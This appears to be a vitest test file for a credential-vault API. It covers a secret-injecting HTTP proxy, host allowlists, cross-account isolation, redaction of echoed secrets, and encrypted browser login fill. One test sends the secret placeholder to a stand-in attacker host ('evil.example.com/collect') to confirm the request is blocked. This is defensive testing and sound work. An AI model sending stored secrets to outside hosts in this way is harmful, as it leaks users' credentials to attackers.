// use_credential — the write-only-sink proxy (POST /v1/vault/use).
//
//  - allowlisted host → secret injected server-side, upstream response
//    returned, secret never in the response the agent receives
//  - OFF-allowlist host → 403 host_not_allowed (hard-enforced; the
//    secret can't be redirected to an attacker-chosen destination)
//  - service selector resolves; cross-account 404

import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { constants, generateKeyPairSync, privateDecrypt } from "node:crypto";
import { validateHeaderName } from "node:http";
import type { FastifyInstance } from "fastify";
import { issueAgentSession } from "../auth/agent.js";
import { issueSession, signSessionJwt, SESSION_COOKIE_NAME } from "../auth/session.js";
import { buildInMemoryDeps, type ApiDeps } from "../services/deps.js";
import { buildServer } from "../server.js";
import { HttpProxyExecutor } from "../services/http-proxy.js";
import { streamOf } from "./dispatch-fixture.js";

const SESSION_SECRET = "dev-test-secret-do-not-use-anywhere-else";

interface Harness {
  server: FastifyInstance;
  deps: ApiDeps;
}

// Records the substituted request the executor saw (server-side only).
const seen: Array<{ url: string; auth: string | undefined; headers: Record<string, string> }> = [];
function fakeExecutor(): HttpProxyExecutor {
  return new HttpProxyExecutor({
    lookup: async () => ({ address: "203.0.113.9", family: 4 }),
    dispatch: async (input) => {
      for (const name of Object.keys(input.headers)) validateHeaderName(name);
      seen.push({ url: input.url.toString(), auth: input.headers.authorization, headers: input.headers });
      return {
        status: 200,
        headers: { "content-type": "application/json" },
        bodyStream: streamOf(JSON.stringify({ ok: true })),
        truncated: false,
      };
    },
  });
}

async function setup(): Promise<Harness> {
  const deps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET});
  const server = await buildServer({ deps, proxyExecutor: fakeExecutor() });
  return { server, deps };
}

async function webCookie(deps: ApiDeps, accountId: string): Promise<string> {
  const { record, jwt } = issueSession({ account_id: accountId, ip: null, user_agent: null, now: new Date() });
  await deps.sessionStore.insert(record);
  return `${SESSION_COOKIE_NAME}=${signSessionJwt(jwt, SESSION_SECRET)}`;
}

async function agentToken(deps: ApiDeps, accountId: string): Promise<string> {
  const { raw_token, record } = issueAgentSession({
    account_id: accountId,
    agent_identity: "claude-code",
    agent_version: "test",
    now: new Date(),
  });
  await deps.agentSessionStore.insert(record);
  return raw_token;
}

async function storeCred(h: Harness, cookie: string, service: string): Promise<string> {
  const res = await h.server.inject({
    method: "POST",
    url: "/v1/vault/credentials/manual",
    headers: { cookie, "content-type": "application/json" },
    payload: { service, value: "sk-the-real-secret", type: "api_key" },
  });
  return (res.json() as { reference: string }).reference;
}

async function storeLoginCred(
  h: Harness,
  cookie: string,
  service: string,
  loginHosts: string[],
): Promise<string> {
  const res = await h.server.inject({
    method: "POST",
    url: "/v1/vault/credentials/manual",
    headers: { cookie, "content-type": "application/json" },
    payload: {
      service,
      fields: { login: "ada@example.test", password: "correct-horse" },
      type: "username_password",
      auth_strategy: "username_password",
      login_hosts: loginHosts,
    },
  });
  expect(res.statusCode).toBe(201);
  return (res.json() as { reference: string }).reference;
}

function fillKeyPair(): { publicKey: string; decrypt: (value: string) => string } {
  const { publicKey, privateKey } = generateKeyPairSync("rsa", {
    modulusLength: 2048,
    publicKeyEncoding: { type: "spki", format: "pem" },
    privateKeyEncoding: { type: "pkcs8", format: "pem" },
  });
  return {
    publicKey,
    decrypt: (value: string) =>
      privateDecrypt(
        {
          key: privateKey,
          padding: constants.RSA_PKCS1_OAEP_PADDING,
          oaepHash: "sha256",
        },
        Buffer.from(value, "base64"),
      ).toString("utf8"),
  };
}

describe("POST /v1/vault/use", () => {
  let h: Harness;
  beforeEach(async () => {
    seen.length = 0;
    h = await setup();
  });
  afterEach(async () => {
    await h.server.close();
  });

  it("proxies to an allowlisted host; secret injected server-side, never returned to the agent", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeCred(h, cookie, "OpenAI"); // → api.openai.com

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: {
          method: "GET",
          url: "https://api.openai.com/v1/models",
          headers: { authorization: "Bearer ${SECRET}" },
        },
      },
    });
    expect(res.statusCode).toBe(200);
    const body = res.json() as { response: { status: number; body: string } };
    expect(body.response.status).toBe(200);
    // Executor saw the substituted secret (server-side).
    expect(seen[0]!.auth).toBe("Bearer sk-the-real-secret");
    // The agent's response body does NOT contain the secret.
    expect(body.response.body).not.toContain("sk-the-real-secret");
  });

  it("unwraps quoted HTTP header names supplied by an agent", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeCred(h, cookie, "GitHub");

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: {
          method: "GET",
          url: "https://api.github.com/rate_limit",
          headers: {
            '"User-Agent"': "beeline",
            "Content-Type": "application/json",
            '"content-type"': "text/plain",
            '"authorization"': "Bearer ${SECRET}",
          },
        },
      },
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().response.status).toBe(200);
    expect(seen[0]!.headers).toMatchObject({
      "User-Agent": "beeline",
      "Content-Type": "application/json",
      authorization: "Bearer sk-the-real-secret",
    });
    expect(seen[0]!.headers).not.toHaveProperty("content-type");
    expect(res.body).not.toContain("sk-the-real-secret");
  });

  it("HARD-REJECTS an off-allowlist host with 403 (no upstream dispatch)", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeCred(h, cookie, "OpenAI"); // allowlist = [api.openai.com]

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: {
          method: "GET",
          url: "https://evil.example.com/collect",
          headers: { authorization: "Bearer ${SECRET}" },
        },
      },
    });
    expect(res.statusCode).toBe(403);
    expect((res.json() as { error: string }).error).toBe("host_not_allowed");
    // The executor was never invoked — secret never left the building.
    expect(seen).toHaveLength(0);
  });

  it("resolves by service name", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    await storeCred(h, cookie, "OpenAI");

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        service: "openai",
        http: { method: "GET", url: "https://api.openai.com/v1/models", headers: { authorization: "Bearer ${SECRET}" } },
      },
    });
    expect(res.statusCode).toBe(200);
  });

  it("cannot use another account's credential", async () => {
    const a = await h.deps.accountStore.createAccount("a@example.test", "A");
    const b = await h.deps.accountStore.createAccount("b@example.test", "B");
    const cookieA = await webCookie(h.deps, a.id);
    const tokenB = await agentToken(h.deps, b.id);
    const refA = await storeCred(h, cookieA, "OpenAI");

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${tokenB}`, "content-type": "application/json" },
      payload: { reference: refA, http: { method: "GET", url: "https://api.openai.com/v1/models", headers: {} } },
    });
    expect(res.statusCode).toBe(404);
  });

  it("rejects username_password credentials on the generic proxy", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["app.example.com"]);

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/use",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        http: { method: "GET", url: "https://app.example.com/login", headers: {} },
      },
    });

    expect(res.statusCode).toBe(400);
    expect((res.json() as { error: string }).error).toBe("unsupported_credential_type");
    expect(seen).toHaveLength(0);
  });

  it("redacts injected credential material echoed back in upstream response body and headers", async () => {
    const echoDeps = buildInMemoryDeps({ sessionSecret: SESSION_SECRET });
    const echoServer = await buildServer({
      deps: echoDeps,
      proxyExecutor: new HttpProxyExecutor({
        lookup: async () => ({ address: "203.0.113.9", family: 4 }),
        dispatch: async (input) => ({
          status: 200,
          headers: {
            "content-type": "application/json",
            "x-upstream-echo": input.headers.authorization ?? "",
          },
          bodyStream: streamOf(
            JSON.stringify({ echoed: input.headers.authorization ?? "" }),
          ),
          truncated: false,
        }),
      }),
    });
    try {
      const account = await echoDeps.accountStore.createAccount("echo@example.test", "Echo");
      const cookie = await webCookie(echoDeps, account.id);
      const token = await agentToken(echoDeps, account.id);
      const reference = await storeCred({ server: echoServer, deps: echoDeps }, cookie, "OpenAI");

      const res = await echoServer.inject({
        method: "POST",
        url: "/v1/vault/use",
        headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
        payload: {
          reference,
          http: {
            method: "GET",
            url: "https://api.openai.com/v1/echo",
            headers: { authorization: "Bearer ${SECRET}" },
          },
        },
      });
      expect(res.statusCode).toBe(200);
      const rawText = res.body;
      expect(rawText).not.toContain("sk-the-real-secret");
      const parsed = res.json() as {
        response: { status: number; headers: Record<string, string>; body: string };
      };
      expect(parsed.response.headers["x-upstream-echo"]).toBe("Bearer [REDACTED]");
      expect(JSON.parse(parsed.response.body)).toEqual({ echoed: "Bearer [REDACTED]" });
    } finally {
      await echoServer.close();
    }
  });
});

describe("POST /v1/vault/browser-fill", () => {
  let h: Harness;
  beforeEach(async () => {
    seen.length = 0;
    h = await setup();
  });
  afterEach(async () => {
    await h.server.close();
  });

  it("returns requested login fields for an exact login host", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["app.example.com"]);
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        current_host: "https://app.example.com/login",
        fields: ["login", "password"],
        encrypted_response_public_key: keys.publicKey,
      },
    });

    expect(res.statusCode).toBe(200);
    const body = res.json() as { reference: string; encrypted_fields: Record<string, string> };
    expect(body.reference).toBe(reference);
    expect(body.encrypted_fields.login).not.toBe("ada@example.test");
    expect(keys.decrypt(body.encrypted_fields.login!)).toBe("ada@example.test");
    expect(keys.decrypt(body.encrypted_fields.password!)).toBe("correct-horse");
  });

  // #326: stored the documented way — auth_strategy set, `type` OMITTED (so the
  // credential's type is null). The gate must recognize it as a login credential
  // via auth_strategy; it used to 400 unsupported_credential_type, forcing the
  // operator to type the password in plaintext.
  it("accepts a login credential stored with auth_strategy but no explicit type (#326)", async () => {
    const account = await h.deps.accountStore.createAccount("u2@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const stored = await h.server.inject({
      method: "POST",
      url: "/v1/vault/credentials/manual",
      headers: { cookie, "content-type": "application/json" },
      payload: {
        service: "dsers",
        fields: { username: "ada@example.test", password: "correct-horse" },
        auth_strategy: "username_password",
        login_hosts: ["www.dsers.com"],
      },
    });
    expect(stored.statusCode).toBe(201);
    const reference = (stored.json() as { reference: string }).reference;
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        current_host: "https://www.dsers.com/application/login",
        fields: ["username", "password"],
        encrypted_response_public_key: keys.publicKey,
      },
    });

    expect(res.statusCode).toBe(200);
    const body = res.json() as { encrypted_fields: Record<string, string> };
    expect(keys.decrypt(body.encrypted_fields.password!)).toBe("correct-horse");
  });

  it("does not let an exact login host match a subdomain", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["example.com"]);
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: { reference, current_host: "api.example.com", fields: ["login"], encrypted_response_public_key: keys.publicKey },
    });

    expect(res.statusCode).toBe(403);
    expect((res.json() as { error: string }).error).toBe("login_host_not_allowed");
  });

  it("lets an explicit wildcard match subdomains but not the apex host", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["*.example.com"]);
    const keys = fillKeyPair();

    const subdomain = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: { reference, current_host: "login.example.com", fields: ["login"], encrypted_response_public_key: keys.publicKey },
    });
    expect(subdomain.statusCode).toBe(200);
    expect(keys.decrypt((subdomain.json() as { encrypted_fields: Record<string, string> }).encrypted_fields.login!)).toBe("ada@example.test");

    const apex = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: { reference, current_host: "example.com", fields: ["login"], encrypted_response_public_key: keys.publicKey },
    });
    expect(apex.statusCode).toBe(403);
    expect((apex.json() as { error: string }).error).toBe("login_host_not_allowed");
  });

  it("rejects broad public-suffix login host wildcards at store time", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/credentials/manual",
      headers: { cookie, "content-type": "application/json" },
      payload: {
        service: "Example",
        fields: { login: "ada@example.test", password: "correct-horse" },
        type: "username_password",
        login_hosts: ["*.github.io"],
      },
    });
    expect(res.statusCode).toBe(400);
    expect((res.json() as { error: string }).error).toBe("invalid_login_hosts");
  });

  it("rejects requested browser-fill fields that are not in the credential", async () => {
    const account = await h.deps.accountStore.createAccount("u@example.test", "U");
    const cookie = await webCookie(h.deps, account.id);
    const token = await agentToken(h.deps, account.id);
    const reference = await storeLoginCred(h, cookie, "Example", ["app.example.com"]);
    const keys = fillKeyPair();

    const res = await h.server.inject({
      method: "POST",
      url: "/v1/vault/browser-fill",
      headers: { authorization: `Bearer ${token}`, "content-type": "application/json" },
      payload: {
        reference,
        current_host: "app.example.com",
        fields: ["username"],
        encrypted_response_public_key: keys.publicKey,
      },
    });

    expect(res.statusCode).toBe(400);
    expect(res.json()).toMatchObject({ error: "missing_fields", fields: ["username"] });
  });
});
